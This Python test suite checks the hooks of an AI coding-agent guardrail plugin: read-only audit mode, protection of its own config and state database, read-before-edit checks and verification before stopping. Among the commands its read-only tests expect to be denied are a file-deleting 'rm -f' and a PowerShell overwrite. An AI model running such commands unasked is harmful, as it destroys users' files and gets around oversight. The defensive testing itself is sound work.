#!/usr/bin/env python3
"""
Automated regression and integration test suite for trustworthy-worker-agent.

Each test below corresponds directly to asserted behaviors:
  1. Manifest (`plugin.json`), hook config (`hooks.json`), and rule byte-size caps (< 24,000 bytes).
  2. Strict protojson camelCase output shapes (zero unrecognized keys; optional defaults omitted).
  3. Registered shell command execution from `hooks.json` with UTF-8 BOM + Unicode and `PLUGIN_DATA`.
  4. Handler-level fail-closed behavior on malformed JSON, missing tool args, and Stop termination-reason safety.
  5. Retirement of legacy signing obligations.
  6. Persistent Read-Only Audit Mode: negated ("Do not apply the fix"), quoted, explanatory, and generic
     continuation inputs keep READ_ONLY; complete safe forms allow, `git branch foo`/`git add` deny, unknown
     shell defers to the host and still records a pre-revision snapshot for retrospective mutation detection.
  7. Strict target-bound anti-tampering: state DB unconditionally denied; file-specific authorization only
     (package name alone denied; negated "Do not update hooks.json" denied; `hooks.json` does not unlock `config.json`).
  8. Direct-read provenance, mutation invalidation, SHA-256 freshness, `CHECKPOINT`, and transcript rotation.
  9. Content-based revision (`git status -uall` covering untracked directories + `git diff HEAD` covering edits to
     already-modified tracked files), interleaved `toolCall.id` correlation, real passing & failing `unittest -v`
     execution, non-informational classifier (`-v` accepted; `-V`, `--version`, `--help`, `pip show pytest`,
     `git grep unittest` rejected), docs-only exemption, and exact Stop-reason assertions.
 10. Pre-proposal `[자체 점검]` ordering, empty-body rejection, and `continuationActive: true`.
 11. ACID SQLite concurrency across 8 parallel subprocesses executing mixed read, edit, and verification events.
 12. Distribution hygiene (no hardcoded local user directories or private conversation UUIDs).
"""

from __future__ import annotations

import concurrent.futures
import json
import os
import re
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
HOOK_SCRIPT = REPO_ROOT / "hooks" / "enforce_trustworthy_worker.py"

ALLOWED_KEYS = {
    "SessionStart": {"injectSteps"},
    "PreInvocation": {"injectSteps", "terminationBehavior"},
    "PreToolUse": {"decision", "reason", "permissionOverrides", "overwrite"},
    "PostToolUse": {"overwriteResult"},
    "Stop": {"decision", "reason"},
}


def run_hook_raw(
    raw_bytes: bytes,
    *,
    env_extra: dict[str, str] | None = None,
    use_registered_shell_cmd: bool = False,
) -> tuple[int, dict, str]:
    env = os.environ.copy()
    if env_extra:
        env.update(env_extra)
    if use_registered_shell_cmd:
        hooks_cfg = json.loads((REPO_ROOT / "hooks.json").read_text(encoding="utf-8"))
        cmd_str = hooks_cfg["trustworthy-worker-enforcer"]["SessionStart"][0]["command"]
        shell_cmd = ["cmd", "/c", cmd_str] if os.name == "nt" else ["sh", "-c", cmd_str]
        proc = subprocess.run(
            shell_cmd,
            input=raw_bytes,
            capture_output=True,
            cwd=str(REPO_ROOT),
            env=env,
            check=False,
        )
    else:
        proc = subprocess.run(
            [sys.executable, str(HOOK_SCRIPT)],
            input=raw_bytes,
            capture_output=True,
            cwd=str(REPO_ROOT),
            env=env,
            check=False,
        )
    out = json.loads(proc.stdout.decode("utf-8"))
    return proc.returncode, out, proc.stderr.decode("utf-8", errors="replace")


def run_hook(payload: dict, *, plugin_data: Path, use_registered_shell_cmd: bool = False) -> dict:
    raw = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    rc, out, stderr = run_hook_raw(
        raw,
        env_extra={"PLUGIN_DATA": str(plugin_data), "PLUGIN_ROOT": str(REPO_ROOT)},
        use_registered_shell_cmd=use_registered_shell_cmd,
    )
    if rc != 0:
        raise AssertionError(f"Hook exited {rc}: stderr={stderr}")
    event = payload.get("hookEventName", "")
    if event in ALLOWED_KEYS:
        unknown = set(out.keys()) - ALLOWED_KEYS[event]
        if unknown:
            raise AssertionError(f"Unrecognized protojson keys for {event}: {unknown}")
    return out


class TestManifestAndHygiene(unittest.TestCase):
    def test_plugin_manifest_valid(self) -> None:
        manifest = json.loads((REPO_ROOT / "plugin.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["name"], "trustworthy-worker-agent")
        self.assertEqual(
            manifest["repository"]["url"],
            "https://github.com/project-parr0t/trustworthy-worker-agent",
        )

    def test_hooks_json_structure_valid(self) -> None:
        hooks = json.loads((REPO_ROOT / "hooks.json").read_text(encoding="utf-8"))
        self.assertIn("trustworthy-worker-enforcer", hooks)
        cfg = hooks["trustworthy-worker-enforcer"]
        self.assertTrue(cfg.get("enabled", True))
        for flat_event in ("SessionStart", "PreInvocation", "Stop"):
            self.assertIsInstance(cfg[flat_event], list)
            self.assertGreaterEqual(len(cfg[flat_event]), 1)
            self.assertIn("command", cfg[flat_event][0])
        for grouped_event in ("PreToolUse", "PostToolUse"):
            self.assertIsInstance(cfg[grouped_event], list)
            self.assertIn("matcher", cfg[grouped_event][0])
            self.assertIn("hooks", cfg[grouped_event][0])
            matcher = cfg[grouped_event][0]["matcher"]
            for required_tool in ("invoke_subagent", "manage_subagents", "manage_task"):
                self.assertIn(required_tool, matcher, f"{grouped_event} matcher missing {required_tool}")

    def test_agents_rule_under_24kb_limit(self) -> None:
        rule_bytes = (REPO_ROOT / "rules" / "AGENTS.md").read_bytes()
        self.assertLess(len(rule_bytes), 24000, f"rules/AGENTS.md is {len(rule_bytes)} bytes (>= 24,000)")
        self.assertGreater(len(rule_bytes), 1000)

    def test_skill_discovery_and_mode_resources(self) -> None:
        # Inspect the shipped discovery surface, separately from hook behavior.
        entry = REPO_ROOT / "skills" / "epistemic-execution-audit" / "SKILL.md"
        manager = REPO_ROOT / "skills" / "trustworthy-prepare" / "SKILL.md"
        rule = (REPO_ROOT / "rules" / "prepare-delegation.md").read_text(encoding="utf-8")
        self.assertRegex(rule, r"(?m)^trigger: always_on$")
        self.assertIn(entry.parent.name, rule)
        self.assertIn("Light", rule)
        for skill in (entry, manager):
            header, body = skill.read_text(encoding="utf-8").split("\n---\n", 1)
            self.assertIn(f"name: {skill.parent.name}\n", header)
            description = header.split("description:", 1)[1]
            self.assertLessEqual(len(description), 1024)
            self.assertLess(len(body.encode()), 24000)
            if skill == entry:
                self.assertRegex(" ".join(description.split()), r"(?i)defaults? to Light\b")
            for mode in ("Light", "Targeted", "Heavy", "Orchestrated", "Swarm", "swarm_dogfighting"):
                self.assertIn(mode, body)
            for link in re.findall(r"\]\(([^)]+\.md)\)", body):
                self.assertTrue((skill.parent / link).is_file(), link)

        body = entry.read_text(encoding="utf-8")
        self.assertIn("## Light\n", body)
        for path in ("references/targeted.md", "references/heavy.md", "../trustworthy-prepare/SKILL.md",
                     "references/swarm.md", "references/swarm_dogfighting.md", "references/panel.md"):
            self.assertIn(f"]({path})", body)
        heavy = (entry.parent / "references" / "heavy.md").read_text(encoding="utf-8")
        self.assertEqual(re.findall(r"(?m)^## (\d+)\.", heavy), list("1234567"))

    def test_rules_apply_before_each_skill_workflow_and_panel_links_resolve(self):
        rules = ("AGENTS.md", "prepare-delegation.md")
        for name in rules:
            rule = (REPO_ROOT / "rules" / name).read_text(encoding="utf-8")
            self.assertRegex(rule, r"(?m)^trigger: always_on$")
        for skill in (REPO_ROOT / "skills").glob("*/SKILL.md"):
            body = skill.read_text(encoding="utf-8").split("\n---\n", 1)[1]
            first_instruction = body.strip().split("\n\n")[1]
            for name in rules:
                self.assertIn(f"](../../rules/{name})", first_instruction, str(skill))
        refs = REPO_ROOT / "skills" / "epistemic-execution-audit" / "references"
        for resource in ("swarm.md", "swarm_dogfighting.md", "panel.md"):
            content = (refs / resource).read_text(encoding="utf-8")
            links = re.findall(r"\]\(([^)]+)\)", content)
            self.assertTrue(links)
            for link in links:
                self.assertTrue((refs / link).is_file(), link)

    def test_no_hardcoded_local_paths_or_uuids(self) -> None:
        uuid_re = re.compile(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}", re.IGNORECASE)
        local_user_re = re.compile(r"(?:C:\\Users\\|/Users/|/home/[a-zA-Z0-9._-]+/)")
        for path in REPO_ROOT.rglob("*"):
            if not path.is_file() or ".git" in path.parts or "__pycache__" in path.parts:
                continue
            if path == Path(__file__).resolve():
                continue
            content = path.read_text(encoding="utf-8", errors="ignore")
            self.assertIsNone(uuid_re.search(content), f"UUID leaked in {path}")
            self.assertIsNone(local_user_re.search(content), f"Local user path leaked in {path}")

    def test_user_mode_shortcut_skills_discovery_and_links(self) -> None:
        expected = {
            "trustworthy-agent-light": "Light",
            "trustworthy-agent-targeted": "Targeted",
            "trustworthy-agent-heavy": "Heavy",
            "trustworthy-agent-orchestrated": "Orchestrated",
            "trustworthy-agent-swarm": "Swarm",
            "trustworthy-agent-dogfighting": "swarm_dogfighting",
        }
        for skill_name, mode_label in expected.items():
            with self.subTest(skill=skill_name):
                skill_md = REPO_ROOT / "skills" / skill_name / "SKILL.md"
                self.assertTrue(skill_md.is_file(), f"Missing {skill_md}")
                raw = skill_md.read_text(encoding="utf-8")
                header, body = raw.split("\n---\n", 1)
                self.assertIn(f"name: {skill_name}\n", header)
                description = header.split("description:", 1)[1]
                self.assertLessEqual(len(description), 1024)
                if skill_name == "trustworthy-agent-light":
                    self.assertRegex(description, r"(?i)automatically active|automatic")
                    self.assertNotRegex(description, r"(?i)never auto-select")
                else:
                    self.assertRegex(description, r"(?i)never auto-select")
                self.assertLess(len(body.encode("utf-8")), 4096)
                first_instruction = body.strip().split("\n\n")[1]
                self.assertIn("](../../rules/AGENTS.md)", first_instruction)
                self.assertIn("](../../rules/prepare-delegation.md)", first_instruction)
                self.assertIn(mode_label, body)
                for link in re.findall(r"\]\(([^)]+)\)", body):
                    target_rel = link.split("#", 1)[0]
                    self.assertTrue((skill_md.parent / target_rel).is_file(), f"Broken link {link} in {skill_md}")
        routing_rule = (REPO_ROOT / "rules" / "prepare-delegation.md").read_text(encoding="utf-8")
        self.assertRegex(routing_rule, r"(?is)light mode is automatically\s+active by default")


class TestMechanicalHooks(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.base = Path(self.tmp.name)
        self.workspace = self.base / "workspace"
        self.artifacts = self.base / "artifacts"
        self.plugin_data = self.base / "plugin_data"
        self.workspace.mkdir()
        self.artifacts.mkdir()
        self.plugin_data.mkdir()
        self.transcript = self.base / "transcript.jsonl"
        self.transcript.write_text("", encoding="utf-8")
        self.conv_id = "test-conv-1"

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def base_payload(self, event: str, **extra) -> dict:
        p = {
            "conversationId": self.conv_id,
            "workspacePaths": [str(self.workspace)],
            "transcriptPath": str(self.transcript),
            "artifactDirectoryPath": str(self.artifacts),
            "modelName": "test-model",
            "lastUserInput": "Implement feature X",
            "hookEventName": event,
            "cwd": str(self.workspace),
        }
        p.update(extra)
        return p

    def append_transcript(self, record: dict) -> None:
        with self.transcript.open("a", encoding="utf-8") as f:
            f.write(json.dumps(record, ensure_ascii=False) + "\n")

    def init_git_repo(self, target_dir: Path | None = None) -> None:
        repo = target_dir or self.workspace
        subprocess.run(["git", "init", "-b", "main"], cwd=str(repo), check=True, capture_output=True)
        subprocess.run(["git", "config", "user.name", "Test User"], cwd=str(repo), check=True)
        subprocess.run(["git", "config", "user.email", "test@example.com"], cwd=str(repo), check=True)
        subprocess.run(["git", "config", "commit.gpgsign", "false"], cwd=str(repo), check=True)

    def test_registered_shell_command_utf8_bom_and_plugin_data_state(self) -> None:
        payload = self.base_payload("SessionStart", lastUserInput="유니코드 테스트")
        bom_bytes = b"\xef\xbb\xbf" + json.dumps(payload, ensure_ascii=False).encode("utf-8")
        rc, out, _ = run_hook_raw(
            bom_bytes,
            env_extra={"PLUGIN_DATA": str(self.plugin_data), "PLUGIN_ROOT": str(REPO_ROOT)},
            use_registered_shell_cmd=True,
        )
        self.assertEqual(rc, 0)
        self.assertIn("injectSteps", out)
        self.assertIn("epistemic-execution-audit", str(out))
        self.assertIn("Light", str(out))
        self.assertIn("rules/AGENTS.md", str(out))
        self.assertIn("rules/prepare-delegation.md", str(out))
        self.assertTrue((self.plugin_data / "state" / "enforcer_state.sqlite3").is_file())

    def test_skill_load_without_session_start_and_context_reset(self):
        def read(path, error=""):
            call = {"name": "read_file", "args": {"Path": str(path)}}
            run_hook(self.base_payload("PostToolUse", toolCall=call, error=error), plugin_data=self.plugin_data)

        def next_call():
            return run_hook(self.base_payload("PreInvocation", invocationNum=1), plugin_data=self.plugin_data)

        skill = REPO_ROOT / "skills" / "trustworthy-prepare" / "SKILL.md"
        unrelated = self.workspace / "SKILL.md"
        unrelated.write_text("Unrelated", encoding="utf-8")
        read(unrelated)
        read(skill, "unavailable")
        self.assertEqual(next_call(), {})
        read(skill)
        first = str(next_call())
        read(skill)
        self.assertEqual(next_call(), {})
        self.append_transcript({"type": "CHECKPOINT", "step_index": 40})
        restored = str(next_call())
        self.assertEqual(next_call(), {})
        for message in (first, restored):
            self.assertIn("rules/AGENTS.md", message)
            self.assertIn("rules/prepare-delegation.md", message)

    def test_live_auditors_require_separate_clean_reports(self):
        def hook(event, **kwargs):
            return run_hook(self.base_payload(event, **kwargs), plugin_data=self.plugin_data)

        members = [{"TypeName": "research", "Role": role, "Prompt": "Inspect independently."}
                   for role in ("Auditor A", "Auditor B")]
        hook("PostToolUse", toolCall={"name": "invoke_subagent", "args": {"Subagents": members}})
        self.append_transcript({"role": "assistant", "content": "All tests passed."})
        self.assertIn("ACTIVE_AUDITS(2)", str(hook("PreInvocation")))
        self.assertIn("ACTIVE-AUDIT STOP BLOCK", str(hook("Stop")))

        def report(role, detail=""):
            path = self.artifacts / f"audit-{role}.md"
            path.write_text(f"AUDIT_ROLE: {role}\n{detail}VERDICT: PASS\n", encoding="utf-8")
            hook("PostToolUse", toolCall={"name": "write_file", "args": {"Path": str(path)}})

        report("Auditor A", "VERDICT: FAIL\n")
        self.assertIn("ACTIVE_AUDITS(2)", str(hook("PreInvocation")))
        report("Auditor A")
        report("Auditor A")
        report("Auditor C")
        self.assertIn("ACTIVE_AUDITS(1)", str(hook("PreInvocation")))
        self.assertIn("ACTIVE-AUDIT STOP BLOCK", str(hook("Stop")))
        report("Auditor B")
        self.assertNotIn("ACTIVE_AUDITS", str(hook("PreInvocation")))
        self.assertEqual(hook("Stop"), {"decision": "allow"})

    def test_panel_bookkeeping_cannot_verify_an_edit(self):
        def post(name, **args):
            run_hook(self.base_payload("PostToolUse", toolCall={"name": name, "args": args}),
                     plugin_data=self.plugin_data)

        post("write_file", Path=str(self.workspace / "sample.py"))
        self.append_transcript({"role": "assistant", "content": "Completed."})
        for command in ("python skills/epistemic-execution-audit/scripts/panel_record.py report.json",
                        r"python tools\checks\panel_record.py report.json"):
            post("run_command", CommandLine=command)
            result = run_hook(self.base_payload("Stop"), plugin_data=self.plugin_data)
            self.assertIn("UNVERIFIED-EDIT STOP BLOCK", str(result))
        post("run_command", CommandLine="python tools/test_sample.py")
        self.assertEqual(run_hook(self.base_payload("Stop"), plugin_data=self.plugin_data), {"decision": "allow"})

    def test_bare_call_defaults_once_without_overriding_arguments_or_task_data(self) -> None:
        def invoke(prompt, number=0):
            payload = self.base_payload("PreInvocation", invocationNum=number, lastUserInput=prompt)
            return run_hook(payload, plugin_data=self.plugin_data)

        for prompt in ("/epistemic-execution-audit", " Epistemic-Execution-Audit ", "trustworthy-worker-agent"):
            with self.subTest(prompt=prompt):
                message = invoke(prompt)["injectSteps"][0]["systemMessage"]["systemMessage"]
                self.assertIn("epistemic-execution-audit", message)
                self.assertIn("Light", message)
                self.assertNotIn("trustworthy-prepare", message)
                self.assertEqual(invoke(prompt, 1), {})
        for prompt in ("/epistemic-execution-audit Heavy", "/trustworthy-prepare",
                       "Explain /epistemic-execution-audit", "Translate 'Orchestrated'"):
            with self.subTest(prompt=prompt):
                self.assertEqual(invoke(prompt), {})

        invoke("Read-only review with 100% branch coverage")
        notice = str(invoke("/epistemic-execution-audit"))
        for tag in ("Light", "READ_ONLY_AUDIT_LOCK", "EXHAUSTIVE_SCOPE"):
            self.assertIn(tag, notice)

    def test_malformed_json_missing_args_and_stop_error_termination(self) -> None:
        rc, out, _ = run_hook_raw(
            b'{"hookEventName": "PreToolUse", INVALID',
            env_extra={"PLUGIN_DATA": str(self.plugin_data)},
        )
        self.assertEqual(rc, 0)
        self.assertEqual(out.get("decision"), "deny")

        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", toolCall={"id": "1", "name": "edit_file", "args": {}}), plugin_data=self.plugin_data)["decision"],
            "deny",
        )
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", toolCall={"id": "2", "name": "run_command", "args": {}}), plugin_data=self.plugin_data)["decision"],
            "deny",
        )
        self.assertEqual(
            run_hook(self.base_payload("Stop", terminationReason="USER_CANCELED", continuationActive=False), plugin_data=self.plugin_data)["decision"],
            "allow",
        )

    def test_pre_invocation_debounces_and_omits_optional_empty_termination(self) -> None:
        out0 = run_hook(
            self.base_payload("PreInvocation", invocationNum=0, lastUserInput="Ensure 1:1 exact parity with zero omissions."),
            plugin_data=self.plugin_data,
        )
        self.assertIn("injectSteps", out0)
        self.assertNotIn("terminationBehavior", out0)
        self.assertIn("FIDELITY_LOCK", out0["injectSteps"][0]["systemMessage"]["systemMessage"])

        out1 = run_hook(
            self.base_payload("PreInvocation", invocationNum=1, lastUserInput="Ensure 1:1 exact parity with zero omissions."),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(out1, {})

    def test_no_signing_obligations(self) -> None:
        for cmd in ("git commit -m example", "git push origin main", "git commit --no-gpg-sign -m example"):
            call = {"id": "example", "name": "run_command", "args": {"CommandLine": cmd}}
            pre = run_hook(self.base_payload("PreToolUse", toolCall=call), plugin_data=self.plugin_data)
            self.assertEqual(pre["decision"], "allow")
            run_hook(self.base_payload("PostToolUse", toolCall=call), plugin_data=self.plugin_data)
        self.assertEqual(run_hook(self.base_payload("Stop"), plugin_data=self.plugin_data)["decision"], "allow")

    def test_verify_before_write_provenance_freshness_checkpoint_and_rotation(self) -> None:
        target = self.workspace / "app.py"
        target.write_text("print('v1')\n", encoding="utf-8")

        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", toolCall={"id": "1", "name": "edit_file", "args": {"filePath": "app.py"}}), plugin_data=self.plugin_data)["decision"],
            "deny",
        )
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "2", "name": "read_file", "args": {"filePath": "app.py"}}), plugin_data=self.plugin_data)
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", toolCall={"id": "3", "name": "edit_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)["decision"],
            "allow",
        )

        # Mutation invalidates direct_read receipt -> next edit denied until re-read
        target.write_text("print('v2')\n", encoding="utf-8")
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "3", "name": "edit_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", toolCall={"id": "4", "name": "edit_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)["decision"],
            "deny",
        )

        # External modification -> STALE-READ deny
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "5", "name": "read_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)
        target.write_text("print('external edit')\n", encoding="utf-8")
        deny_stale = run_hook(self.base_payload("PreToolUse", toolCall={"id": "6", "name": "edit_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)
        self.assertEqual(deny_stale["decision"], "deny")
        self.assertIn("STALE-READ", deny_stale["reason"])

        # CHECKPOINT and transcript rotation both invalidate readReceipts
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "7", "name": "read_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)
        self.append_transcript({"step_index": 42, "source": "SYSTEM", "type": "CHECKPOINT", "content": "Summary"})
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", toolCall={"id": "8", "name": "edit_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)["decision"],
            "deny",
        )

        run_hook(self.base_payload("PostToolUse", toolCall={"id": "9", "name": "read_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)
        self.transcript.write_text("{}", encoding="utf-8")
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", toolCall={"id": "10", "name": "edit_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)["decision"],
            "deny",
        )

    def test_persistent_read_only_negations_shell_tiers_and_mutation_snapshot(self) -> None:
        self.init_git_repo()
        target = self.workspace / "service.py"
        target.write_text("x = 1\n", encoding="utf-8")
        subprocess.run(["git", "add", "."], cwd=str(self.workspace), check=True)
        subprocess.run(["git", "commit", "-m", "init"], cwd=str(self.workspace), check=True, capture_output=True)

        run_hook(self.base_payload("PostToolUse", toolCall={"id": "1", "name": "read_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)

        ro_prompt = "Read-only review. Explain how you would fix the problem, but do not modify anything."
        run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput=ro_prompt), plugin_data=self.plugin_data)

        # Negated, quoted, explanatory, and continuation messages MUST ALL preserve READ_ONLY!
        for must_stay_ro in (
            "Proceed.",
            "Continue.",
            "진행해",
            "Do not apply the fix.",
            "Do not edit the code.",
            'Explain what "apply the fix" means.',
            "Should we edit the files?",
        ):
            run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput=must_stay_ro), plugin_data=self.plugin_data)
            self.assertEqual(
                run_hook(
                    self.base_payload("PreToolUse", lastUserInput=must_stay_ro, toolCall={"id": "2", "name": "edit_file", "args": {"Path": str(target)}}),
                    plugin_data=self.plugin_data,
                )["decision"],
                "deny",
                f"Input must NOT unlock READ_ONLY: {must_stay_ro}",
            )

        # Safe complete forms -> allow; mutating git forms -> deny; unknown script -> host policy
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", lastUserInput="Proceed.", toolCall={"id": "s1", "name": "run_command", "args": {"CommandLine": "git branch --list"}}), plugin_data=self.plugin_data)["decision"],
            "allow",
        )
        for bad_shell in (
            "git branch new-feat",
            "git remote add x https://example.com",
            "git add service.py",
            "git log --output=report.txt",
            'git log "--output=report.txt"',
            "git log -oreport.txt",
            "rm -f service.py",
        ):
            self.assertEqual(
                run_hook(self.base_payload("PreToolUse", lastUserInput="Proceed.", toolCall={"id": "sb", "name": "run_command", "args": {"CommandLine": bad_shell}}), plugin_data=self.plugin_data)["decision"],
                "deny",
                f"Expected deny in READ_ONLY for: {bad_shell}",
            )

        # Unknown commands use host permissions. Keep a snapshot to catch actual mutations.
        shell_res = run_hook(
            self.base_payload("PreToolUse", lastUserInput="Proceed.", toolCall={"id": "ask-1", "name": "run_command", "args": {"CommandLine": "python inspect_script.py"}}),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(shell_res, {"decision": "allow"})
        target.write_text("x = 999\n", encoding="utf-8")
        run_hook(
            self.base_payload("PostToolUse", lastUserInput="Proceed.", toolCall={"id": "ask-1", "name": "run_command", "args": {"CommandLine": "python inspect_script.py"}}),
            plugin_data=self.plugin_data,
        )
        self.append_transcript({"step_index": 7, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "Inspection complete."})
        stop_ro = run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False), plugin_data=self.plugin_data)
        self.assertEqual(stop_ro["decision"], "continue")
        self.assertIn("READ-ONLY VIOLATION DETECTED", stop_ro["reason"])

        # Artifact layout: nested .gemini/artifacts allowed; workspace==artifact rejected
        nested_art = self.workspace / ".gemini" / "antigravity" / "artifacts"
        nested_art.mkdir(parents=True)
        self.assertEqual(
            run_hook(
                self.base_payload("PreToolUse", lastUserInput="Proceed.", artifactDirectoryPath=str(nested_art), toolCall={"id": "a1", "name": "write_file", "args": {"Path": str(nested_art / "REPORT.md")}}),
                plugin_data=self.plugin_data,
            )["decision"],
            "allow",
        )
        self.assertEqual(
            run_hook(
                self.base_payload("PreToolUse", lastUserInput="Proceed.", artifactDirectoryPath=str(self.workspace), toolCall={"id": "a2", "name": "write_file", "args": {"Path": str(self.workspace / "REPORT.md")}}),
                plugin_data=self.plugin_data,
            )["decision"],
            "deny",
        )

        # Explicit affirmative write authorization unlocks READ_ONLY (re-read target since it changed)
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "rr", "name": "read_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)
        unlock_prompt = "Apply the fix and edit the code now."
        run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput=unlock_prompt), plugin_data=self.plugin_data)
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", lastUserInput=unlock_prompt, toolCall={"id": "u1", "name": "edit_file", "args": {"Path": str(target)}}), plugin_data=self.plugin_data)["decision"],
            "allow",
        )

    def test_pretool_repeated_read_only_calls_defer_without_permission_overrides(self) -> None:
        calls = [
            ("run_command", {"CommandLine": "Get-Content source.py | Select-Object -First 30"}),
            ("run_command", {"CommandLine": "python inspect_project.py"}),
            ("run_command", {"CommandLine": "python relay.py verify --provider claude --packet packet.json"}),
            ("invoke_subagent", {"Subagents": [{"TypeName": kind, "Prompt": "Relay only"}
                                               for kind in ("claude-proxy", "opencodex-proxy")]}),
        ]
        for round_id in range(2):
            for index, (name, args) in enumerate(calls):
                payload = self.base_payload(
                    "PreToolUse", lastUserInput="검토만 해줘.",
                    toolCall={"name": name, "id": f"{round_id}-{index}", "args": args},
                )
                self.assertEqual(run_hook(payload, plugin_data=self.plugin_data), {"decision": "allow"})
        for name, args in [
            ("run_command", {"CommandLine": "Set-Content source.py bad"}),
            ("write_file", {"Path": str(self.workspace / "new.py")}),
            ("invoke_subagent", {"TypeName": "self", "Prompt": "Modify files"}),
        ]:
            payload = self.base_payload("PreToolUse", lastUserInput="계속해", toolCall={"name": name, "args": args})
            result = run_hook(payload, plugin_data=self.plugin_data)
            self.assertEqual(result["decision"], "deny")
            self.assertIn("READ-ONLY", result["reason"])

    def test_target_bound_anti_tampering_and_negations(self) -> None:
        hook_file = self.workspace / "trustworthy-worker-agent" / "hooks.json"
        hook_file.parent.mkdir(parents=True)
        hook_file.write_text("{}", encoding="utf-8")
        fake_cfg = self.workspace / ".gemini" / "config" / "config.json"
        fake_cfg.parent.mkdir(parents=True)
        fake_cfg.write_text("{}", encoding="utf-8")
        state_db = self.plugin_data / "state" / "enforcer_state.sqlite3"
        run_hook(self.base_payload("SessionStart"), plugin_data=self.plugin_data)
        for p in (hook_file, fake_cfg, state_db):
            run_hook(self.base_payload("PostToolUse", toolCall={"id": p.name, "name": "read_file", "args": {"Path": str(p)}}), plugin_data=self.plugin_data)

        # 1. Package name mentioning README must NOT unlock hooks.json!
        self.assertEqual(
            run_hook(
                self.base_payload("PreToolUse", lastUserInput="Update README.md in trustworthy-worker-agent", toolCall={"id": "1", "name": "edit_file", "args": {"Path": str(hook_file)}}),
                plugin_data=self.plugin_data,
            )["decision"],
            "deny",
        )
        # 2. Negated instruction ("Do not update hooks.json.") MUST BE DENIED!
        self.assertEqual(
            run_hook(
                self.base_payload("PreToolUse", lastUserInput="Do not update hooks.json.", toolCall={"id": "2", "name": "edit_file", "args": {"Path": str(hook_file)}}),
                plugin_data=self.plugin_data,
            )["decision"],
            "deny",
        )
        # 3. File-specific affirmative authorization unlocks hooks.json ONLY — NOT config.json, NEVER state_db!
        auth_hooks = "Update hooks.json timeout to 15s"
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", lastUserInput=auth_hooks, toolCall={"id": "3", "name": "edit_file", "args": {"Path": str(hook_file)}}), plugin_data=self.plugin_data)["decision"],
            "allow",
        )
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", lastUserInput=auth_hooks, toolCall={"id": "4", "name": "edit_file", "args": {"Path": str(fake_cfg)}}), plugin_data=self.plugin_data)["decision"],
            "deny",
        )
        self.assertEqual(
            run_hook(self.base_payload("PreToolUse", lastUserInput="Edit enforcer_state.sqlite3 directly", toolCall={"id": "5", "name": "edit_file", "args": {"Path": str(state_db)}}), plugin_data=self.plugin_data)["decision"],
            "deny",
        )

    def test_content_revision_untracked_dirs_verbose_unittest_and_exact_stop_reason(self) -> None:
        self.init_git_repo()
        mod = self.workspace / "calc.py"
        mod.write_text("def add(a, b): return a + b\n", encoding="utf-8")
        test_file = self.workspace / "test_calc.py"
        test_file.write_text(
            "import unittest, calc\nclass T(unittest.TestCase):\n def test_add(self): self.assertEqual(calc.add(1,2), 3)\n",
            encoding="utf-8",
        )
        subprocess.run(["git", "add", "."], cwd=str(self.workspace), check=True)
        subprocess.run(["git", "commit", "-m", "init"], cwd=str(self.workspace), check=True, capture_output=True)

        # 1. Docs-only edit does NOT trigger unverified-edit Stop block
        doc = self.workspace / "NOTES.md"
        doc.write_text("# docs\n", encoding="utf-8")
        run_hook(self.base_payload("PostToolUse", toolCall={"id": "d1", "name": "edit_file", "args": {"Path": str(doc)}}), plugin_data=self.plugin_data)
        self.append_transcript({"step_index": 1, "source": "MODEL", "type": "PLANNER_RESPONSE", "content": "Updated NOTES.md."})
        self.assertEqual(
            run_hook(self.base_payload("Stop", terminationReason="NO_TOOL_CALL", continuationActive=False), plugin_data=self.plugin_data)["decision"],
            "allow",
        )

        # 2. Create untracked subdirectory file + edit tracked file, then run REAL verbose `python -m unittest discover -s . -v`
        sub_dir = self.workspace / "untracked_pkg"
        sub_dir.mkdir()
        sub_file = sub_dir / "helper.py"
        sub_file.write_text("VAL = 1\n", encoding="utf-8")
        mod.write_text("def add(a, b): return a + b + 0\n", encoding="utf-8")

        real_pass = subprocess.run([sys.executable, "-B", "-m", "unittest", "discover", "-s", ".", "-v"], cwd=str(self.workspace), capture_output=True)
        self.assertEqual(real_pass.returncode, 0)
        run_hook(
            self.base_payload("PostToolUse", toolCall={"id": "v-pass", "name": "run_command", "args": {"CommandLine": "python -m unittest discover -s . -v"}}),
            plugin_data=self.plugin_data,
        )

